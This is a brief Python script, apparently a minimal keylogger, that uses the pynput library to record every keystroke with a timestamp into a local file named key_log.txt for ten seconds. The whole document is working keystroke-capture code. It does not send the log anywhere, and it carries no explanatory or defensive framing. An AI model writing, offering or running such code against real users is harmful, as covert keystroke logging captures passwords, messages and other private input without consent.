from pynput.keyboard import Key, Listener
import logging

logging.basicConfig(filename=("key_log.txt"), level=logging.DEBUG, format=" %(asctime)s - %(message)s" )

def on_press(key):
    logging.info(str(key))

with Listener(on_press=on_press) as listener:
    listener.join(10)  # captures for 10 seconds
